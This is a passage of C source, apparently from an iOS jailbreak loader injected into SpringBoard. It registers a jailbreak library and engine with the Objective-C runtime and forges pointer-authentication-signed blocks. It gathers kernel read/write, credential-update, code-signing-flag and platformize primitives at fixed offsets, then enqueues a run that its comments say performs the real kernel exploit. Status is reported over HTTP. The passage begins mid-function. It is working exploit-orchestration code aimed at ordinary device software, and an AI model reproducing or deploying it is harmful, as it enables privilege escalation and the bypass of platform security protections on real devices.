    r = map_and_relocate(engbuf, ENG_LEN, &e.eng_base, &e.eng_size, &e.eng_text_end, 3, e.choma_base, &e);
    if (r < 0) {
        ft = e.jb_resolved_host; dec = (long)(-r);
        arena_addr = ((u64)e.missing_hash << 32) | e.missing_index;
        code = (int)(-r); goto done;
    }
    if (e.auth_binds != 1421 || e.binds != 156 || e.auth_rebinds != 300 || e.rebinds != 2258) {
        ft = e.auth_binds; dec = e.binds;
        arena_addr = ((u64)e.auth_rebinds << 32) | (u32)e.rebinds;
        code = 419; goto done;
    }
    // L2r: first live ObjC bridge probe. Resolve runtime entry points through
    // the host dlsym bridge, ask for ExecPatchRecord before registration
    // (expected NULL), register ONLY our mapped libjailbreak image, then ask
    // again. RelaxinEngine is still mapped but not yet passed to ObjC.
    u64 fn_getclass = (u64)rlx_host_dlsym(s_sym_getclass);
    u64 fn_mapimages = (u64)rlx_host_dlsym(s_sym_mapimages);
    if (!fn_getclass || !fn_mapimages) { code = 441; goto done; }
    u64 jb_class_before = rlx_host_call4(fn_getclass, (u64)s_class_jb, 0, 0);
    const char *paths[1]; const void *mhdrs[1];
    paths[0] = s_jb_fake_path; mhdrs[0] = (const void *)e.jb_base;
    (void)rlx_host_call4(fn_mapimages, 1, (u64)paths, (u64)mhdrs);
    u64 jb_class_after = rlx_host_call4(fn_getclass, (u64)s_class_jb, 0, 0);
    // Register the already fully relocated Engine image with the same live
    // runtime. It has 42 classes and one NSValue category; libjailbreak is
    // already mapped so Engine's metadata dependencies are available.
    paths[0] = s_engine_fake_path; mhdrs[0] = (const void *)e.eng_base;
    (void)rlx_host_call4(fn_mapimages, 1, (u64)paths, (u64)mhdrs);
    u64 engine_class = rlx_host_call4(fn_getclass, (u64)s_class_engine, 0, 0);
    u64 rtenv_class = rlx_host_call4(fn_getclass, (u64)s_class_rtenv, 0, 0);
    ft = (long)jb_class_after; dec = (long)engine_class; arena_addr = rtenv_class;
    if (jb_class_before != 0) code = 442;
    else if (jb_class_after == 0) code = 443;
    else if (engine_class == 0) code = 444;
    else if (rtenv_class == 0) code = 445;
    else {
        // L2t: materialize all official Relaxin.app resources to /tmp.
        u32 res_done = 0;
        long sr = sync_resources(arena + 0x300000, &res_done);
        if (sr < 0) {
            ft = (long)res_done; dec = (long)(-sr); arena_addr = (u64)(u32)code;
            code = 446;
        } else {
            // L3a harmless Foundation/Engine construction. No runWithManifest,
            // no task execute, no kernel exploit primitive is invoked here.
            u64 fn_msg = (u64)rlx_host_dlsym(s_sym_msgSend);
            u64 fn_sel = (u64)rlx_host_dlsym(s_sym_selreg);
            if (!fn_msg || !fn_sel) { code = 447; goto done; }
            u64 c_nsstring = rlx_host_call4(fn_getclass, (u64)s_cls_NSString, 0, 0);
            u64 c_nsbundle = rlx_host_call4(fn_getclass, (u64)s_cls_NSBundle, 0, 0);
            u64 c_nsurl = rlx_host_call4(fn_getclass, (u64)s_cls_NSURL, 0, 0);
            if (!c_nsstring || !c_nsbundle || !c_nsurl) { code = 448; goto done; }
            u64 sel_utf8 = rlx_host_call4(fn_sel, (u64)s_sel_stringUTF8, 0, 0);
            if (!sel_utf8) { code = 449; goto done; }
            u64 ns_res = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)s_resources_root);
            u64 ns_data = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)s_dir_data);
            u64 ns_cache = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)s_dir_cache);
            u64 ns_tmp = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)s_dir_tmp);
            if (!ns_res || !ns_data || !ns_cache || !ns_tmp) { code = 450; goto done; }
            u64 sel_bundle = rlx_host_call4(fn_sel, (u64)s_sel_bundleWithPath, 0, 0);
            if (!sel_bundle) { code = 451; goto done; }
            u64 bundle = rlx_host_call4(fn_msg, c_nsbundle, sel_bundle, ns_res);
            if (!bundle) { code = 452; goto done; }
            u64 sel_url = rlx_host_call4(fn_sel, (u64)s_sel_fileURLWithPath, 0, 0);
            if (!sel_url) { code = 453; goto done; }
            u64 url_data = rlx_host_call4(fn_msg, c_nsurl, sel_url, ns_data);
            u64 url_cache = rlx_host_call4(fn_msg, c_nsurl, sel_url, ns_cache);
            u64 url_tmp = rlx_host_call4(fn_msg, c_nsurl, sel_url, ns_tmp);
            if (!url_data || !url_cache || !url_tmp) { code = 454; goto done; }
            ft = (long)bundle; dec = (long)url_data; arena_addr = url_cache;
            u64 sel_alloc = rlx_host_call4(fn_sel, (u64)s_sel_alloc, 0, 0);
            u64 sel_init_env = rlx_host_call4(fn_sel, (u64)s_sel_initEnv, 0, 0);
            if (!sel_alloc || !sel_init_env) { code = 455; goto done; }
            u64 env_alloc = rlx_host_call4(fn_msg, rtenv_class, sel_alloc, 0);
            if (!env_alloc) { code = 456; goto done; }
            u64 env = rlx_host_call7(fn_msg, env_alloc, sel_init_env, bundle,
                                     url_data, url_cache, url_tmp);
            if (!env) { code = 457; goto done; }
            u64 sel_init_engine = rlx_host_call4(fn_sel, (u64)s_sel_initEngine, 0, 0);
            if (!sel_init_engine) { code = 458; goto done; }
            u64 engine_alloc = rlx_host_call4(fn_msg, engine_class, sel_alloc, 0);
            if (!engine_alloc) { code = 459; goto done; }
            u64 engine_obj = rlx_host_call4(fn_msg, engine_alloc, sel_init_engine, env);
            if (!engine_obj) { code = 460; goto done; }
            u64 sel_rt = rlx_host_call4(fn_sel, (u64)s_sel_runtimeEnvironment, 0, 0);
            u64 sel_add = rlx_host_call4(fn_sel, (u64)s_sel_additionalNames, 0, 0);
            if (!sel_rt || !sel_add) { code = 461; goto done; }
            u64 got_env = rlx_host_call4(fn_msg, engine_obj, sel_rt, 0);
            u64 names_arr = rlx_host_call4(fn_msg, engine_obj, sel_add, 0);
            if (got_env != env) { code = 462; goto done; }
            if (!names_arr) { code = 463; goto done; }
            // L3b: build the official 14-key manifest as an NSString-valued
            // NSMutableDictionary. This remains inert: runWithManifest is NOT
            // sent and no Engine task is enqueued.
            u64 cls_dict = rlx_host_call4(fn_getclass, (u64)s_cls_NSMutableDictionary, 0, 0);
            if (!cls_dict) { code = 464; goto done; }
            u64 sel_init = rlx_host_call4(fn_sel, (u64)s_sel_init, 0, 0);
            u64 sel_set = rlx_host_call4(fn_sel, (u64)s_sel_setObject, 0, 0);
            u64 sel_count = rlx_host_call4(fn_sel, (u64)s_sel_count, 0, 0);
            if (!sel_init || !sel_set || !sel_count) { code = 465; goto done; }
            u64 dict = rlx_host_call7(fn_msg, cls_dict, sel_alloc, 0, 0, 0, 0);
            if (!dict) { code = 466; goto done; }
            dict = rlx_host_call7(fn_msg, dict, sel_init, 0, 0, 0, 0);
            if (!dict) { code = 467; goto done; }
            const char *mp = s_manifest_pairs;
            for (int i = 0; i < 14; i++) {
                const char *keyc = mp;
                while (*mp) mp++;
                mp++;
                const char *valc = mp;
                while (*mp) mp++;
                mp++;
                u64 key = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)keyc);
                u64 val = rlx_host_call4(fn_msg, c_nsstring, sel_utf8, (u64)valc);
                if (!key || !val) { code = 468; goto done; }
                (void)rlx_host_call7(fn_msg, dict, sel_set, val, key, 0, 0);
            }
            u64 dict_count = rlx_host_call7(fn_msg, dict, sel_count, 0, 0, 0, 0);
            if (dict_count != 14) {
                ft = (long)dict_count; dec = (long)dict; arena_addr = names_arr;
                code = 469; goto done;
            }
            // L3c: harmless read-only readiness checks only.
            u64 sel_detect = rlx_host_call4(fn_sel, (u64)s_sel_detectJailbroken, 0, 0);
            if (!sel_detect) { code = 470; goto done; }
            u64 detect_result = rlx_host_call4(fn_msg, engine_obj, sel_detect, 0);
            u64 rtfn = choma_lookup(e.eng_base, s_sym_runtime_supported, &e);
            if (!rtfn) { code = 471; goto done; }
            u64 rtfn_signed = sign_auth(rtfn, 0, 0);
            if (!rtfn_signed) { code = 472; goto done; }
            u64 runtime_supported = rlx_host_call4(rtfn_signed, 0, 0, 0);
            if (!detect_result) { /* expected: not yet jailbroken */ }
            if (!runtime_supported) { ft = detect_result; dec = runtime_supported; code = 474; goto done; }
            // L3d: formally enqueue the official Engine with a fully built
            // manifest. Both callbacks are NULL per the public ABI. This call
            // returns after enqueue; background tasks now perform the real
            // kernel exploit/bootstrap. The raw thread MUST stay alive so the
            // process and queued tasks survive.
            u64 sel_run = rlx_host_call4(fn_sel, (u64)s_sel_runWithManifest, 0, 0);
            if (!sel_run) { code = 475; goto done; }
            // Prepare a real arm64e global Block updateHandler and a read-only
            // heartbeat pthread. The block follows Clang arm64e ABI:
            // 32-byte global block {isa,flags=0x50000000,reserved,invoke,
            // descriptor}; isa signed DA key2 modifier0x6ae1|slot, invoke
            // signed IA key0 with address diversity=slot address.
            struct rlx_monitor *m = (struct rlx_monitor *)(arena + 0x2000000);
            m->engine = engine_obj; m->fn_msg = fn_msg; m->fn_sel = fn_sel;
            m->fn_sleep = (u64)rlx_host_dlsym("sleep");
            m->fn_fflush = (u64)rlx_host_dlsym("fflush");
            m->fn_proc_self = sign_auth(e.jb_base + 0x232c4ULL, 0, 0);
            m->fn_proc_find = sign_auth(e.jb_base + 0xe264ULL, 0, 0);
            m->fn_proc_ucred = sign_auth(e.jb_base + 0xe528ULL, 0, 0);
            m->fn_proc_update = sign_auth(e.jb_base + 0x25d14ULL, 0, 0);
            m->fn_kreadbuf = sign_auth(e.eng_base + 0x7fa80ULL, 0, 0);
            m->fn_kwritebuf = sign_auth(e.eng_base + 0x7fb4cULL, 0, 0);
            m->fn_kread_prot = sign_auth(e.jb_base + 0x14d68ULL, 0, 0);
            m->fn_kwrite_prot = sign_auth(e.jb_base + 0x14da8ULL, 0, 0);
            m->fn_csflags_update = sign_auth(e.jb_base + 0xe6c0ULL, 0, 0);
            m->fn_mac_label_set = sign_auth(e.jb_base + 0xeb0cULL, 0, 0);
            m->fn_proc_getcsflags = sign_auth(e.jb_base + 0xe618ULL, 0, 0);
            m->fn_rocket_kread32 = sign_auth(e.eng_base + 0x7f838ULL, 0, 0);
            m->fn_rocket_kread64 = sign_auth(e.eng_base + 0x7f928ULL, 0, 0);
            m->rocket_off_prev = *(volatile u32 *)(e.eng_base + 0xd1db0ULL);
            m->rocket_off_pid = *(volatile u32 *)(e.eng_base + 0xd1db8ULL);
            m->fn_platformize = sign_auth(e.eng_base + 0x7d344ULL, 0, 0);
            u64 sel_post = rlx_host_call4(fn_sel, (u64)s_sel_postController, 0, 0);
            m->ctl = sel_post ? rlx_host_call4(fn_msg, engine_obj, sel_post, 0) : 0;
            m->sel_detect = sel_detect;
            m->sel_avail = sel_post ? rlx_host_call4(fn_sel, (u64)s_sel_isAvailable, 0, 0) : 0;
            m->sel_root = sel_post ? rlx_host_call4(fn_sel, (u64)s_sel_hasRootHide, 0, 0) : 0;
            m->sel_installed = sel_post ? rlx_host_call4(fn_sel, (u64)s_sel_basebinMatches, 0, 0) : 0;
            m->sel_stage = rlx_host_call4(fn_sel, (u64)s_sel_stage, 0, 0);
            m->sel_message = rlx_host_call4(fn_sel, (u64)s_sel_message, 0, 0);
            m->sel_position = rlx_host_call4(fn_sel, (u64)s_sel_position, 0, 0);
            m->sel_status = rlx_host_call4(fn_sel, (u64)s_sel_status, 0, 0);
            m->sel_utf8 = rlx_host_call4(fn_sel, (u64)s_sel_UTF8String, 0, 0);
            m->sel_count = rlx_host_call4(fn_sel, (u64)s_sel_count, 0, 0);
            m->sel_code = rlx_host_call4(fn_sel, (u64)s_sel_code, 0, 0);
            m->sel_domain = rlx_host_call4(fn_sel, (u64)s_sel_domain, 0, 0);
            m->sel_desc = rlx_host_call4(fn_sel, (u64)s_sel_localizedDescription, 0, 0);
            m->sel_utf8b = m->sel_utf8;
            m->sel_userinfo = rlx_host_call4(fn_sel, (u64)s_sel_userInfo, 0, 0);
            m->sel_description = rlx_host_call4(fn_sel, (u64)s_sel_description, 0, 0);
            m->tid = 0; m->spawn_rc = 0xdead; m->ticks = 0;
            m->upd_seq = m->seen_seq = m->upd_ft = m->upd_dec = m->upd_arena = 0;
            m->done_seq = m->done_seen = m->done_code = m->done_dom = m->done_desc = m->done_uhash = 0;
            m->diag_sent = m->diag_bytes = m->diag_fd = m->selftest_done = m->selftest_pid = 0;
            m->esc_done = m->esc_status = m->esc_self = m->esc_kern = m->esc_kern_ucred = 0;
            for (int bi = 0; bi < 384; bi++) m->errbuf[bi] = 0;
            if (m->ctl && m->fn_sleep && m->sel_detect && m->sel_avail && m->sel_root && m->sel_installed &&
                m->sel_stage && m->sel_message && m->sel_position && m->sel_status && m->sel_utf8 && m->sel_count &&
                m->sel_code && m->sel_domain && m->sel_desc && m->sel_userinfo && m->sel_description)
                mon_addr = (u64)m;
            u64 upd_block_addr = 0;
            u64 comp_block_addr = 0;
            if (mon_addr) {
                u64 isa_c = host_symbol(s_sym_globalBlock);
                if (!isa_c) isa_c = host_symbol(s_sym_globalBlock2);
                struct rlx_update_block *ub = (struct rlx_update_block *)(arena + 0x2001000);
                u64 baddr = (u64)ub;
                u64 da_mod = (baddr & 0x0000ffffffffffffULL) | 0x6ae1000000000000ULL;
                void *inv_c = __builtin_ptrauth_strip((void *)&rlx_update_handler, 0);
                u64 inv_slot = baddr + 0x10;
                if (isa_c) {
                    ub->isa = (u64)__builtin_ptrauth_sign_unauthenticated((void *)isa_c, 2, da_mod);
                    ub->flags = 0x50000000u; ub->reserved = 0;
                    ub->invoke = (u64)__builtin_ptrauth_sign_unauthenticated(inv_c, 0, inv_slot);
                    ub->descriptor = baddr + 0x30;
                    ub->monitor = mon_addr;
                    u64 *desc = (u64 *)(baddr + 0x30);
                    desc[0] = 0; desc[1] = 32; desc[2] = (u64)s_block_update_sig; desc[3] = 0;
                    upd_block_addr = baddr;
                }
                if (isa_c && upd_block_addr) {
                    struct rlx_update_block *cb = (struct rlx_update_block *)(arena + 0x2001100);
                    u64 caddr = (u64)cb;
                    u64 da_mod_c = (caddr & 0x0000ffffffffffffULL) | 0x6ae1000000000000ULL;
                    void *inv_c2 = __builtin_ptrauth_strip((void *)&rlx_completion_handler, 0);
                    cb->isa = (u64)__builtin_ptrauth_sign_unauthenticated((void *)isa_c, 2, da_mod_c);
                    cb->flags = 0x50000000u; cb->reserved = 0;
                    cb->invoke = (u64)__builtin_ptrauth_sign_unauthenticated(inv_c2, 0, caddr + 0x10);
                    cb->descriptor = caddr + 0x30;
                    cb->monitor = mon_addr;
                    u64 *desc2 = (u64 *)(caddr + 0x30);
                    desc2[0] = 0; desc2[1] = 32; desc2[2] = (u64)s_block_completion_sig; desc2[3] = 0;
                    comp_block_addr = caddr;
                }
            }
            // Redirect C stdio fd1/fd2 to a file in the already-created
            // SpringBoard /tmp/relaxin/rx46 tree, so low-level credential-adoption
            // diagnostics (not sent to unified log) can be read back by worker.
            long dfd = sys_open(s_diag_log_path, 0x601, 0644);
            u64 fdup2 = (u64)rlx_host_dlsym("dup2");
            if (dfd >= 0 && fdup2) {
                (void)rlx_host_call4(fdup2, (u64)dfd, 1, 0);
                (void)rlx_host_call4(fdup2, (u64)dfd, 2, 0);
                (void)rlx_host_call4(fdup2, (u64)dfd, 200, 0);
                if (dfd > 2 && dfd != 200) sys_close(dfd);
                u64 pre[2];
                pre[0] = 0x504152455354584cULL; // parent-channel marker
                pre[1] = (u32)sys_getpid();
                (void)sys_write(200, pre, sizeof(pre));
            }
            // Install our native diagnostic tap via exported
            // _rlx_engine_set_log_handler (+0x8bc94). Engine later calls the
            // stored handler with (level, formatted_line, aux) through blraaz.
            u64 setlog = sign_auth(e.eng_base + 0x8bc94ULL, 0, 0);
            void *tapc = __builtin_ptrauth_strip((void *)&rlx_log_tap, 0);
            u64 taps = sign_auth((u64)tapc, 0, 0);
            if (setlog && taps) (void)rlx_host_call4(setlog, taps, 0, 0);
            keep_alive = 1;
            (void)rlx_host_call7(fn_msg, engine_obj, sel_run, dict, upd_block_addr, comp_block_addr, 0);
            ft = 1; // enqueued marker
            dec = (long)engine_obj;
            arena_addr = dict;
            code = 0;
        }
    }
done:
    (void)http_report((int)code, ft, dec, arena_addr);
    if (keep_alive) {
        // Engine run call returned after enqueueing its private background
        // queue. Return to the assembly entry bridge and then back to the
        // original dyld/TweakLoader caller so SpringBoard's main runloop stays
        // alive. Do NOT sys_exit (would kill SpringBoard/tasks) or block here.
        if (mon_addr) {
            struct rlx_monitor *m = (struct rlx_monitor *)mon_addr;
            u64 pcreate = (u64)rlx_host_dlsym("pthread_create");
            if (pcreate) {
                void *workerc = __builtin_ptrauth_strip((void *)&rlx_monitor_worker, 0);
                u64 workers = sign_auth((u64)workerc, 0, 0);
                m->spawn_rc = rlx_host_call7(pcreate, (u64)&m->tid, 0, workers, (u64)m, 0, 0);
            } else m->spawn_rc = 0xffffffffULL;
        }
        return;
    }
    sys_exit(code);
}
